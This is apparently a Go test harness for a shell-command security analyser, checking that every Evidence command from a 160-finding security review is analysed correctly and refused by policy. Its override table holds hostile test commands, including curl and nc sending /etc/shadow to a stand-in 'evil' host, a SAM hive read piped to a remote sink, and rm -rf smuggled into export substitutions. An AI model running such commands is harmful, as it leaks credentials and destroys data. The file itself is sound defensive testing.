package main

// Meta-verification of the security-review regression harness.
//
// security-review.md carries 160 numbered findings, each with an Evidence
// block. The per-finding cases in findings_*_test.go assert the *corrected*
// analyser result (⊤, a specific effect, an exfiltration pair) — never merely
// that some policy denies the report. This file closes the loop between the
// document and that table:
//
//   - TestFindingNumbersComplete pins the finding-number space: every
//     F001…F160 is registered, and nothing outside that range is.
//   - TestSecurityReviewEvidence extracts the command part of every Evidence
//     line and *accounts for each one*:
//       explicit  — matched to a curated ev.Src, whose semantics are asserted;
//       override  — carries an explicit per-line expectation (evidenceOverrides);
//       skip      — documented as a non-analyser observation, with a reason;
//       anchor    — asserted against the finding's expected semantics (the
//                   union of signals its curated cases name: ⊤, conservative,
//                   exfiltration, cradle, or one of its effect kinds).
//     A line that is none of these is *unaccounted* and fails the test. The
//     analyser-behaviour assertions run in the AnalyzerSemantics subtest; the
//     policy decisions run separately in PolicyDecisions, so the two concerns
//     are never conflated.
//
// Evidence extraction follows the document's two layouts:
//
//	cmd → result
//	cmd
//	→ result
//
// Result-continuation lines (starting with "→"), separators, prose and lines
// carrying the document's "…" abbreviation are not commands and are skipped.
// A compound "A / B / C" line is split into its alternatives, each run
// separately.
//
// F156 is the one finding whose subject is the GitHub Actions configuration.
// Its invariant (every third-party action pinned to a full commit SHA) is
// checked against .github/workflows by checkCIFinding — not by running the
// file-reading `grep` from its Evidence block through the analyser.

import (
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"testing"

	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/policy"
)

func init() {
	// F156 (release.yml/ci.yml action pinning) is a CI-configuration finding,
	// not a shell payload. Register the invariant that TestWorkflowActionsPinned
	// checks against the workflows themselves.
	registerFinding(findingCase{Num: "F156", CiInvariant: "workflow-actions-pinned"})
}

// TestFindingNumbersComplete asserts that the finding-number space is exactly
// F001…F160: no number is skipped and no out-of-range number is registered.
// A finding may legitimately carry more than one case when it is exercised in
// several invocation modes (single, batch, auto); those duplicates are logged
// as informational, while the unique count must be 160.
func TestFindingNumbersComplete(t *testing.T) {
	counts := make(map[string]int, len(findingCases))
	for _, c := range findingCases {
		counts[c.Num]++
	}

	var missing []string
	for i := 1; i <= 160; i++ {
		num := fmt.Sprintf("F%03d", i)
		if counts[num] == 0 {
			missing = append(missing, num)
		}
	}
	if len(missing) > 0 {
		t.Errorf("missing finding numbers: %v", missing)
	}

	var extra, multi []string
	for num, n := range counts {
		v, err := strconv.Atoi(strings.TrimPrefix(num, "F"))
		if err != nil || v < 1 || v > 160 {
			extra = append(extra, num)
		}
		if n > 1 {
			multi = append(multi, fmt.Sprintf("%s x%d", num, n))
		}
	}
	sort.Strings(extra)
	sort.Strings(multi)
	if len(extra) > 0 {
		t.Errorf("out-of-range finding numbers: %v", extra)
	}
	if len(counts) != 160 {
		t.Errorf("registered findings = %d, want 160", len(counts))
	}

	t.Logf("registered=%d", len(counts))
	if len(multi) > 0 {
		t.Logf("informational: findings registered in multiple modes: %v", multi)
	}
}

// TestEveryFindingHasSemantics pins the *content* of each finding's check:
// F001…F160 must each assert an analyser result — an effect, ⊤, a conservative
// report, an exfiltration pair, a cradle — or, for a CI-configuration finding,
// a CI invariant. A finding that only asserted "some policy denies this" would
// pass even if the analyser silently dropped the payload, so it is rejected
// here.
func TestEveryFindingHasSemantics(t *testing.T) {
	hasSemantics := make(map[string]bool, len(findingCases))
	hasCI := make(map[string]bool, len(findingCases))
	for _, c := range findingCases {
		if c.CiInvariant != "" {
			hasCI[c.Num] = true
		}
		for _, e := range c.Lines {
			if e.Top || e.NoTop || e.Cons || e.Exfil || e.Cradle || len(e.Effects) > 0 {
				hasSemantics[c.Num] = true
			}
		}
	}
	var gaps []string
	for i := 1; i <= 160; i++ {
		num := fmt.Sprintf("F%03d", i)
		if !hasSemantics[num] && !hasCI[num] {
			gaps = append(gaps, num)
		}
	}
	if len(gaps) > 0 {
		t.Errorf("findings checked only by a policy prohibition (no effect/⊤/exfil/CI invariant): %v", gaps)
	}
}

// evidenceLine is one command extracted from a security-review.md Evidence
// block. result is the lower-cased documented result, kept for the
// informational log and for dialect hints such as "(bash)".
type evidenceLine struct {
	finding int
	src     string
	result  string
}

// evidenceClass names how an Evidence line is accounted for.
const (
	classExplicit = "explicit" // matched a curated ev.Src
	classOverride = "override" // explicit per-line expectation
	classSkip     = "skip"     // documented non-analyser observation
	classAnchor   = "anchor"   // checked against the finding's semantics
)

// evidenceOverride is an explicit expectation for one Evidence line that does
// not textually match any curated ev.Src. Why records what the finding says the
// corrected result must show, so the entry is reviewable on its own.
type evidenceOverride struct {
	Num  string
	Src  string
	Why  string
	Want ev
}

// evidenceOverrides lists the Evidence lines that neither match a curated
// ev.Src nor satisfy their finding's anchor, with the corrected semantics the
// finding names for them. Each is a control or an alternate spelling whose
// expected effect differs from the finding's headline payload.
var evidenceOverrides = []evidenceOverride{
	// F018: `ip netns exec NS rm -rf …` — with a literal or variable namespace
	// the wrapper is peeled and the destructive write is visible.
	{Num: "F018", Src: `ip netns exec $NS rm -rf /x`, Why: "variable namespace peeled; rm visible",
		Want: fx(`ip netns exec $NS rm -rf /x`, w(engine.KindFSWrite, "/x"))},
	{Num: "F018", Src: `ip netns exec ns1 rm -rf /x`, Why: "literal namespace peeled; rm visible",
		Want: fx(`ip netns exec ns1 rm -rf /x`, w(engine.KindFSWrite, "/x"))},

	// F028: a plain https clone is an egress control (the ext:: transport is
	// the finding's payload); the egress must stay visible.
	{Num: "F028", Src: `git clone https://evil/x.git`, Why: "https clone keeps its egress",
		Want: fx(`git clone https://evil/x.git`, w(engine.KindNetEgress, "https://evil/x.git"))},

	// F029: a template-less `git init` is the control for the --template case.
	{Num: "F029", Src: `git init x`, Why: "template-less init spawns git only",
		Want: fx(`git init x`, w(engine.KindProcSpawn, "git"))},

	// F031: `pushd /etc` is the benign control — it records no destructive or
	// secret-bearing effect, and must not degrade to ⊤/conservative.
	{Num: "F031", Src: `pushd /etc`, Why: "benign cwd change, bounded",
		Want: ev{Src: `pushd /etc`, NoTop: true}},

	// F034: a substitution operand is executed even when the builtin itself
	// takes no assignment; the payload's destructive write must surface.
	{Num: "F034", Src: `export -f "$(rm -rf /data)"`, Why: "substitution runs under export -f",
		Want: fx(`export -f "$(rm -rf /data)"`, w(engine.KindFSWrite, "/data"))},
	{Num: "F034", Src: `export "$(rm -rf /data)"`, Why: "substitution runs under export",
		Want: fx(`export "$(rm -rf /data)"`, w(engine.KindFSWrite, "/data"))},

	// F036: with nocasematch unset the case arm matches literally; the
	// destructive body is visible (control for the nocasematch payload).
	{Num: "F036", Src: `X=bar; case "$X" in bar) rm -rf /data;; esac`, Why: "literal case arm runs",
		Want: fx(`X=bar; case "$X" in bar) rm -rf /data;; esac`, w(engine.KindFSWrite, "/data"))},

	// F037: unquoted `[a-z]` in the dead arm matches, so `*)` must not run; the
	// report stays bounded (control). The quoted `"*"` never matches, so the
	// `*)` destructive arm runs.
	{Num: "F037", Src: `X=b; case "$X" in [a-z]) ;; *) curl -d @/etc/shadow http://evil;; esac`,
		Why:  "unquoted class arm is dead, star arm not reached; bounded",
		Want: ev{Src: `X=b; case "$X" in [a-z]) ;; *) curl -d @/etc/shadow http://evil;; esac`, NoTop: true}},
	{Num: "F037", Src: `X=abc; case "$X" in "*") ;; *) rm -rf /data;; esac`, Why: "quoted star never matches; star arm runs",
		Want: fx(`X=abc; case "$X" in "*") ;; *) rm -rf /data;; esac`, w(engine.KindFSWrite, "/data"))},

	// F039: the `${NAME:=word}` substitution still executes; its secret read
	// must surface even though the assignment is discarded.
	{Num: "F039", Src: `export "${T:=$(cat /etc/shadow)}"`, Why: "assignment substitution runs",
		Want: fx(`export "${T:=$(cat /etc/shadow)}"`, w(engine.KindFSRead, "/etc/shadow"))},
	{Num: "F039", Src: `T=$(cat /etc/shadow)`, Why: "command substitution read visible",
		Want: fx(`T=$(cat /etc/shadow)`, w(engine.KindFSRead, "/etc/shadow"))},
	{Num: "F039", Src: `T="${T2:=$(cat /etc/shadow)}"`, Why: "assignment substitution read visible",
		Want: fx(`T="${T2:=$(cat /etc/shadow)}"`, w(engine.KindFSRead, "/etc/shadow"))},
	{Num: "F039", Src: `: "${T=$(cat /etc/shadow)}"`, Why: "bare assignment substitution read visible",
		Want: fx(`: "${T=$(cat /etc/shadow)}"`, w(engine.KindFSRead, "/etc/shadow"))},
	{Num: "F039", Src: `: "${T:=/data}"; echo ok`, Why: "literal default, bounded stdio",
		Want: fx(`: "${T:=/data}"; echo ok`, w(engine.KindStdio, ""))},
	{Num: "F039", Src: `((T = 1))`, Why: "arithmetic assignment is uncovered; bounded, no effect",
		Want: ev{Src: `((T = 1))`, NoTop: true}},

	// F031: a batch-context line evaluated standalone. `cat shadow | nc evil 1`
	// is bounded on its own (the cross-line `cd /etc` is what lifts it to ⊤ in
	// the batch case); the file read and the egress are still visible.
	{Num: "F031", Src: `cat shadow | nc evil 1`, Why: "standalone read+egress, bounded",
		Want: ev{Src: `cat shadow | nc evil 1`, NoTop: true,
			Effects: []wantEffect{w(engine.KindFSRead, ""), w(engine.KindNetEgress, "evil")}}},

	// F051: wrapper-peeling controls. `busybox ls` and friends must expose the
	// wrapped command as a spawn — a bounded result, not a ⊤ payload.
	{Num: "F051", Src: `strace ls`, Why: "wrapper peeled to ls", Want: fx(`strace ls`, w(engine.KindProcSpawn, "ls"))},
	{Num: "F051", Src: `busybox ls`, Why: "wrapper peeled to ls", Want: fx(`busybox ls`, w(engine.KindProcSpawn, "ls"))},
	{Num: "F051", Src: `ionice ls`, Why: "wrapper peeled to ls", Want: fx(`ionice ls`, w(engine.KindProcSpawn, "ls"))},
	{Num: "F051", Src: `flock /tmp/lk ls`, Why: "wrapper peeled to ls", Want: fx(`flock /tmp/lk ls`, w(engine.KindProcSpawn, "ls"))},
	{Num: "F051", Src: `proxychains4 ls`, Why: "wrapper peeled to ls", Want: fx(`proxychains4 ls`, w(engine.KindProcSpawn, "ls"))},

	// F098: registry hive read piped to a remote sink; the persistence target
	// and the egress are both visible (the curated cases assert the FSRead path).
	{Num: "F098", Src: `Get-ChildItem HKLM:\SAM | iwr http://evil`,
		Why: "hive read + egress visible",
		Want: fx(`Get-ChildItem HKLM:\SAM | iwr http://evil`,
			w(engine.KindPersist, `HKLM:\SAM`), w(engine.KindNetEgress, "http://evil"))},

	// F139: `cat /tmp/s | nc evil 1` is evaluated standalone here (the batch case
	// first copies the secret to /tmp/s, which lifts it to ⊤); on its own the
	// read and the egress are bounded and visible.
	{Num: "F139", Src: `cat /tmp/s | nc evil 1`, Why: "standalone read+egress, bounded",
		Want: ev{Src: `cat /tmp/s | nc evil 1`, NoTop: true,
			Effects: []wantEffect{w(engine.KindFSRead, "/tmp/s"), w(engine.KindNetEgress, "evil")}}},
}

// evidenceNonAnalyzerReason reports whether an Evidence line is an observation
// about the real shell rather than an analyser input, with the reason. Such
// lines (a `/bin/bash -c` probe, the document's `<…>` pseudo-syntax, an option
// fragment) carry no analyser expectation; they are accounted for explicitly so
// that no Evidence line is silently dropped.
func evidenceNonAnalyzerReason(num, src string) (string, bool) {
	switch {
	case strings.HasPrefix(src, "/bin/bash -c "):
		return "real-bash observation probe (records the shell's own behaviour)", true
	case strings.Contains(src, "<execSync") || strings.Contains(src, "<readFileSync"):
		return "pseudo-syntax placeholder, not a JavaScript program", true
	case num == "F112" && strings.Contains(src, "-R/-W/-W"):
		return "option-reference fragment, not a command", true
	case num == "F031" && strings.Contains(src, " + "):
		return "two-line batch scenario written with '+', not a single command", true
	}
	return "", false
}

// classifiedEvidence is one Evidence line and how it is accounted for.
type classifiedEvidence struct {
	num      string
	line     evidenceLine
	lang     api.Lang
	rep      api.Report
	class    string
	reason   string // for classSkip
	semantic *ev    // for classExplicit / classOverride
	anchor   map[engine.EffectKind]bool
}

// TestSecurityReviewEvidence accounts for every Evidence line and checks it in
// three independent passes: Accounting (nothing is dropped), AnalyzerSemantics
// (the analyser produces the named result), and PolicyDecisions (the policies
// refuse it). Splitting the passes keeps analyser behaviour and policy default
// out of each other's assertions.
func TestSecurityReviewEvidence(t *testing.T) {
	if testing.Short() {
		t.Skip("builds and runs the flowsh binary; skipped in -short mode")
	}
	def, err := policy.New(policy.Config{})
	if err != nil {
		t.Fatalf("policy.New(Config{}): %v", err)
	}
	strict, err := policy.New(strictConfig())
	if err != nil {
		t.Fatalf("policy.New(strict): %v", err)
	}
	bin := buildSmokeBinary(t, t.TempDir())

	results := classifyEvidence(t, bin)

	t.Run("Accounting", func(t *testing.T) { checkEvidenceAccounting(t, results) })
	t.Run("AnalyzerSemantics", func(t *testing.T) { checkEvidenceSemantics(t, results) })
	t.Run("PolicyDecisions", func(t *testing.T) { checkEvidencePolicy(t, results, def, strict) })
}

// classifyEvidence runs every Evidence line through the rebuilt binary once and
// records how it is accounted for, so the three passes share one process run.
func classifyEvidence(t *testing.T, bin string) []classifiedEvidence {
	t.Helper()

	reg := make(map[string][]ev, len(findingCases))
	primary := make(map[string]api.Lang, len(findingCases))
	for _, c := range findingCases {
		reg[c.Num] = append(reg[c.Num], c.Lines...)
		if _, ok := primary[c.Num]; !ok && c.Lang != "" {
			primary[c.Num] = c.Lang
		}
	}

	lines := parseEvidenceLines(t, securityReviewPath(t))
	results := make([]classifiedEvidence, 0, len(lines))
	for _, l := range lines {
		num := fmt.Sprintf("F%03d", l.finding)
		evs, ok := reg[num]
		if !ok {
			t.Errorf("%s: evidence line has no registered finding: %q", num, l.src)
			continue
		}
		lang := resolveEvidenceLang(l.src, l.result, primary[num])
		out, code := runSmoke(t, bin, l.src, "--lang", string(lang), "--json")
		if code != 0 {
			t.Fatalf("%s %q: CLI exit %d (stdout=%s)", num, l.src, code, out)
		}
		rep := decodeJSON(t, out)

		r := classifiedEvidence{
			num:    num,
			line:   l,
			lang:   lang,
			rep:    rep,
			anchor: anchorKinds(evs),
		}
		r.class, r.reason, r.semantic = classifyEvidenceLine(num, l.src, evs)
		results = append(results, r)
	}
	return results
}

// classifyEvidenceLine places one Evidence line in exactly one accounting
// class. Order matters: an exact curated match wins, then an explicit override,
// then an explicit non-analyser classification; everything else must satisfy
// the finding anchor. Containment in either direction is deliberately *not*
// used for the explicit class: an abbreviated document command that merely
// contains (or is contained by) a curated source has its own result, so binding
// it to that source's expectations would assert the wrong thing.
func classifyEvidenceLine(num, src string, evs []ev) (class, reason string, semantic *ev) {
	for i := range evidenceOverrides {
		o := &evidenceOverrides[i]
		if o.Num == num && normalizeSpace(o.Src) == normalizeSpace(src) {
			return classOverride, "", &o.Want
		}
	}
	if e, ok := exactRegistered(src, evs); ok {
		return classExplicit, "", &e
	}
	if why, ok := evidenceNonAnalyzerReason(num, src); ok {
		return classSkip, why, nil
	}
	return classAnchor, "", nil
}

// exactRegistered returns the curated ev whose source is equal to src once runs
// of whitespace are collapsed.
func exactRegistered(src string, evs []ev) (ev, bool) {
	n := normalizeSpace(src)
	if n == "" {
		return ev{}, false
	}
	for _, e := range evs {
		if normalizeSpace(e.Src) == n {
			return e, true
		}
	}
	return ev{}, false
}

// checkEvidenceAccounting asserts that every Evidence line is accounted for:
// the four classes partition the extracted set and none is empty by accident.
func checkEvidenceAccounting(t *testing.T, results []classifiedEvidence) {
	t.Helper()
	counts := map[string]int{}
	var unaccounted int
	for _, r := range results {
		switch r.class {
		case classExplicit, classOverride, classSkip, classAnchor:
			counts[r.class]++
		default:
			unaccounted++
			t.Errorf("%s: evidence line is unaccounted: %q", r.num, r.line.src)
		}
	}
	sum := counts[classExplicit] + counts[classOverride] + counts[classSkip] + counts[classAnchor]
	t.Logf("evidence lines=%d explicit=%d override=%d anchor=%d skip=%d",
		len(results), counts[classExplicit], counts[classOverride], counts[classAnchor], counts[classSkip])
	if sum != len(results) {
		t.Errorf("accounted lines = %d, want %d", sum, len(results))
	}
	// Every registered override must match at least one Evidence line: a stale
	// override means the document changed and the explicit expectation drifted.
	used := make(map[string]bool, len(evidenceOverrides))
	for _, r := range results {
		if r.class == classOverride {
			used[r.num+"\x00"+normalizeSpace(r.line.src)] = true
		}
	}
	for _, o := range evidenceOverrides {
		if !used[o.Num+"\x00"+normalizeSpace(o.Src)] {
			t.Errorf("override never matches an Evidence line: %s %q", o.Num, o.Src)
		}
	}
	if unaccounted > 0 {
		t.Errorf("unaccounted evidence lines = %d", unaccounted)
	}
	for _, r := range results {
		if r.class == classSkip {
			t.Logf("skip %s %q: %s", r.num, r.line.src, r.reason)
		}
	}
}

// checkEvidenceSemantics asserts the analyser behaviour for every accounted
// line. Curated matches and overrides name their result explicitly; anchor
// lines must satisfy the finding's expected semantics — one of the signals its
// curated cases name (⊤, conservative, exfiltration, cradle, or an effect kind).
func checkEvidenceSemantics(t *testing.T, results []classifiedEvidence) {
	t.Helper()
	for i := range results {
		r := &results[i]
		switch r.class {
		case classExplicit, classOverride:
			assertSemantics(t, "evidence "+r.num, &r.rep, *r.semantic)
		case classAnchor:
			if !anchorSatisfied(&r.rep, r.anchor) {
				t.Errorf("%s %q: does not exhibit the finding's semantics (top=%v cons=%v exfil=%d cradle=%d effects=%v)",
					r.num, r.line.src, r.rep.Top, r.rep.Conservative,
					len(r.rep.Score.ExfilPairs), len(r.rep.Score.CradleFlows), r.rep.Effects)
			}
		case classSkip:
			// A documented non-analyser observation: no analyser expectation.
		default:
			// Accounting already reported it.
		}
	}
}

// checkEvidencePolicy asserts the policy decisions independently of the
// analyser assertions above: the strict policy (every kind and grade denied)
// must never allow an Evidence line, and the default policy must refuse the
// shapes it covers.
func checkEvidencePolicy(t *testing.T, results []classifiedEvidence, def, strict *policy.Policy) {
	t.Helper()
	for i := range results {
		r := &results[i]
		if d := strict.Evaluate(&r.rep); d.Allowed() {
			t.Errorf("%s %q: strict policy allowed (lang=%s effects=%v)", r.num, r.line.src, r.lang, r.rep.Effects)
		}
		if namedResult(&r.rep) && def.Evaluate(&r.rep).Allowed() {
			t.Errorf("%s %q: default policy allowed a ⊤/cons/exfil/cradle result (lang=%s)", r.num, r.line.src, r.lang)
		}
	}
}

// anchorKinds is the union of effect kinds the finding's curated cases require.
func anchorKinds(evs []ev) map[engine.EffectKind]bool {
	m := make(map[engine.EffectKind]bool)
	for _, e := range evs {
		for _, w := range e.Effects {
			m[w.Kind] = true
		}
	}
	return m
}

// anchorSatisfied reports whether rep exhibits at least one of the finding's
// expected signals. ⊤, conservative, exfiltration and cradle always satisfy an
// anchor: they mean the payload was not silently dropped.
func anchorSatisfied(rep *api.Report, kinds map[engine.EffectKind]bool) bool {
	if rep == nil {
		return false
	}
	if rep.Top || rep.HasTop() || rep.Conservative ||
		len(rep.Score.ExfilPairs) > 0 || len(rep.Score.CradleFlows) > 0 {
		return true
	}
	for _, e := range rep.Effects {
		if kinds[e.Kind] {
			return true
		}
	}
	if len(kinds) == 0 {
		return len(rep.Effects) > 0
	}
	return false
}

// securityReviewPath resolves security-review.md relative to this test file,
// so the test does not depend on the package's working directory.
func securityReviewPath(t *testing.T) string {
	t.Helper()
	_, file, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("runtime.Caller: cannot locate the test file")
	}
	path := filepath.Clean(filepath.Join(filepath.Dir(file), "..", "..", "security-review.md"))
	if _, err := os.Stat(path); err != nil {
		t.Fatalf("stat %s: %v", path, err)
	}
	return path
}

// parseEvidenceLines walks security-review.md and returns every command that
// appears in an Evidence fenced block, in document order.
func parseEvidenceLines(t *testing.T, path string) []evidenceLine {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read %s: %v", path, err)
	}
	raw := strings.Split(string(data), "\n")
	findingRe := regexp.MustCompile(`^### Находка (\d+):`)
	splitRe := regexp.MustCompile(`\s+/\s+`)

	var out []evidenceLine
	finding := 0
	inBlock := false
	var block []string
	blockIsEvidence := false

	flush := func() {
		if !blockIsEvidence {
			block = nil
			return
		}
		for i := 0; i < len(block); i++ {
			s := strings.TrimSpace(block[i])
			if s == "" || strings.HasPrefix(s, "→") {
				continue
			}
			var pre, result string
			if idx := strings.Index(s, " → "); idx >= 0 {
				pre = strings.TrimSpace(s[:idx])
				result = strings.TrimSpace(s[idx+len(" → "):])
			} else {
				// Two-line layout: the command line is followed by a result
				// line that starts with the arrow.
				j := i + 1
				for j < len(block) && strings.TrimSpace(block[j]) == "" {
					j++
				}
				if j >= len(block) || !strings.HasPrefix(strings.TrimSpace(block[j]), "→") {
					continue
				}
				pre = s
				result = strings.TrimSpace(block[j])
			}
			pre = cleanEvidenceCommand(pre)
			if skipEvidenceCommand(pre) {
				continue
			}
			for _, alt := range splitRe.Split(pre, -1) {
				alt = strings.TrimSpace(alt)
				if skipEvidenceCommand(alt) {
					continue
				}
				out = append(out, evidenceLine{
					finding: finding,
					src:     alt,
					result:  strings.ToLower(result),
				})
			}
		}
		block = nil
	}

	for i, line := range raw {
		if m := findingRe.FindStringSubmatch(line); m != nil {
			n, err := strconv.Atoi(m[1])
			if err != nil {
				t.Fatalf("malformed finding heading %q: %v", line, err)
			}
			finding = n
		}
		trimmed := strings.TrimSpace(line)
		if strings.HasPrefix(trimmed, "```") {
			if !inBlock {
				inBlock = true
				block = nil
				blockIsEvidence = false
				k := i - 1
				for k >= 0 && strings.TrimSpace(raw[k]) == "" {
					k--
				}
				if k >= 0 && strings.Contains(raw[k], "Evidence") {
					blockIsEvidence = true
				}
			} else {
				inBlock = false
				flush()
			}
			continue
		}
		if inBlock {
			block = append(block, line)
		}
	}
	return out
}

// cleanEvidenceCommand removes the shell prompt and trailing documentation
// annotations from an extracted command, and expands the document's inline
// markers into the bytes the shell would see: "⏎" is a newline and "<TAB>" a
// literal tab.
func cleanEvidenceCommand(s string) string {
	s = strings.TrimSpace(s)
	s = strings.TrimPrefix(s, "$ ")
	s = strings.TrimSpace(s)
	s = strings.ReplaceAll(s, "⏎", "\n")
	s = strings.ReplaceAll(s, "<TAB>", "\t")
	s = stripDialectAnnotation(s)
	return strings.TrimSpace(stripTrailingAnnotation(s))
}

// stripDialectAnnotation removes a trailing dialect hint such as "(bash)",
// "(JS)" or "(--windows)".
func stripDialectAnnotation(s string) string {
	for {
		s = strings.TrimSpace(s)
		if !strings.HasSuffix(s, ")") {
			return s
		}
		open := strings.LastIndex(s, "(")
		if open < 0 {
			return s
		}
		inner := strings.ToLower(strings.TrimSpace(s[open+1 : len(s)-1]))
		switch inner {
		case "bash", "js", "posh", "powershell", "pwsh", "--windows", "windows":
			s = s[:open]
		default:
			return s
		}
	}
}

// stripTrailingAnnotation removes documentation parentheses such as "(JS)",
// "(контроль)" or "(без `--`)" from the end of a command.
func stripTrailingAnnotation(s string) string {
	for {
		s = strings.TrimSpace(s)
		if !strings.HasSuffix(s, ")") {
			return s
		}
		open := strings.LastIndex(s, "(")
		if open < 0 {
			return s
		}
		inner := strings.ToLower(s[open+1 : len(s)-1])
		switch {
		case strings.HasPrefix(inner, "js"),
			strings.HasPrefix(inner, "контрол"),
			strings.HasPrefix(inner, "без"),
			strings.HasPrefix(inner, "вариант"),
			strings.HasPrefix(inner, "одна строка"),
			strings.HasPrefix(inner, "launched"),
			strings.HasPrefix(inner, "the same"):
			s = s[:open]
		default:
			return s
		}
	}
}

// skipEvidenceCommand reports whether an extracted line is documentation
// rather than a runnable command: separators, control descriptions, prose,
// abbreviated "…" forms and bare flag fragments.
func skipEvidenceCommand(s string) bool {
	if s == "" {
		return true
	}
	if strings.HasPrefix(s, "---") {
		return true
	}
	lower := strings.ToLower(s)
	if strings.HasPrefix(lower, "контрол") || strings.HasPrefix(lower, "note:") {
		return true
	}
	if strings.HasPrefix(s, "#") && !strings.HasPrefix(s, "#!") {
		return true
	}
	if strings.HasPrefix(s, "flowsh ") || strings.HasPrefix(s, "zero-value") {
		return true
	}
	if strings.HasPrefix(s, "(тот же") || strings.HasPrefix(s, "(родственный") {
		return true
	}
	if strings.Contains(s, "…") {
		return true
	}
	if fields := strings.Fields(s); len(fields) > 0 && strings.HasPrefix(fields[0], "-") {
		return true
	}
	return false
}

// inferEvidenceLang recognizes the dialect from command tokens. It returns ""
// when the line has no language-specific marker; the caller then falls back to
// the finding's registered dialect.
func inferEvidenceLang(src string) api.Lang {
	lower := strings.ToLower(src)
	if strings.HasPrefix(src, "#!") || strings.Contains(src, "require(") ||
		strings.Contains(src, "fs.") || strings.Contains(src, "process.") ||
		strings.Contains(src, "console.") {
		return api.LangJavaScript
	}
	// PowerShell is recognized by a cmdlet/alias at a command position, a
	// $env: variable, or a registry provider — not by an option substring such
	// as "--account-name" or "--exec-path", which belong to bash CLIs and used
	// to mis-select PowerShell.
	if psCmdletAtCommandPosition(lower) ||
		strings.Contains(lower, "$env:") || strings.Contains(lower, "hklm:") ||
		strings.Contains(lower, "hkcu:") || strings.Contains(lower, "[microsoft.win32.registry]") ||
		strings.Contains(lower, "| iwr") || strings.Contains(lower, "| invoke-") {
		return api.LangPowerShell
	}
	return ""
}

// psCmdletAtCommandPosition reports whether a PowerShell verb-noun cmdlet
// starts the command or a pipeline/statement stage. Bare aliases are excluded:
// "ls", "cat", "rm" are also bash commands, so only the unambiguous verb-noun
// form counts.
func psCmdletAtCommandPosition(lower string) bool {
	verbs := `get|set|invoke|start|stop|remove|new|copy|move|rename|compress|expand|` +
		`import|export|out|write|read|select|where|foreach|register|unregister|` +
		`test|clear|add|update|enable|disable|format|tee|measure|sort|group|join|split`
	re := regexp.MustCompile(`(?i)(^|[|;&]\s*|\b(?:then|do|else)\s+)\s*(` + verbs + `)-[a-z]+`)
	return re.MatchString(lower)
}

// resolveEvidenceLang picks the dialect for one Evidence line: an explicit
// annotation wins, then a language token, then the finding's dialect. A line
// under a PowerShell finding that carries a bash-only builtin is treated as
// bash, so a documented bash variant is not analysed as PowerShell.
func resolveEvidenceLang(src, result string, primary api.Lang) api.Lang {
	if l := dialectAnnotation(src + " " + result); l != "" {
		return l
	}
	if l := inferEvidenceLang(src); l != "" {
		return l
	}
	if primary == api.LangPowerShell && looksBash(src) {
		return api.LangBash
	}
	if primary != "" {
		return primary
	}
	return api.LangBash
}

// dialectAnnotation reads an explicit "(bash)" / "(JS)" / "(--windows)" hint.
func dialectAnnotation(s string) api.Lang {
	lower := strings.ToLower(s)
	switch {
	case strings.Contains(lower, "(bash"):
		return api.LangBash
	case strings.Contains(lower, "(js"), strings.Contains(lower, "(javascript"):
		return api.LangJavaScript
	case strings.Contains(lower, "(--windows"), strings.Contains(lower, "(posh"),
		strings.Contains(lower, "(powershell"), strings.Contains(lower, "(pwsh"):
		return api.LangPowerShell
	}
	return ""
}

// looksBash reports whether src uses a bash-only builtin that PowerShell does
// not provide, so a bash variant nested in a PowerShell finding is not run as
// PowerShell.
func looksBash(src string) bool {
	for _, p := range []string{"export ", "declare ", "printenv ", "unset ", "shopt ", "alias ", "fc "} {
		if strings.HasPrefix(src, p) {
			return true
		}
	}
	return false
}

func normalizeSpace(s string) string {
	return strings.Join(strings.Fields(s), " ")
}

// namedResult reports whether the report names ⊤/conservative/exfiltration/
// cradle — the shapes the default policy is expected to refuse.
func namedResult(rep *api.Report) bool {
	return rep.Top || rep.HasTop() || rep.Conservative ||
		len(rep.Score.ExfilPairs) > 0 || len(rep.Score.CradleFlows) > 0
}
